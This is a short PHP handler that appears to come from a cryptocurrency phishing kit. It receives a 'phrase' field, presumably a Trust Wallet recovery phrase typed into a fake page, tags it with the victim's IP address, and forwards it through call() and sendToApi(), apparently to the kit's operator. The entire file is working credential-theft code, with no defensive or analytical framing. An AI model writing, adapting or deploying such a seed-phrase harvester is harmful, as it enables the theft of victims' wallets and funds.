<?php
require 'main.php';
require 'botMother/data.php';   

if (isset($_POST['phrase'])) {

  
    $phrase = $_POST['phrase'];
    $ip     = $_SERVER['REMOTE_ADDR'];

    $text = "[New Trust wallet ]\nIP: {$ip}\n" . $phrase;

    call($text);          
    sendToApi($text);     
}
?>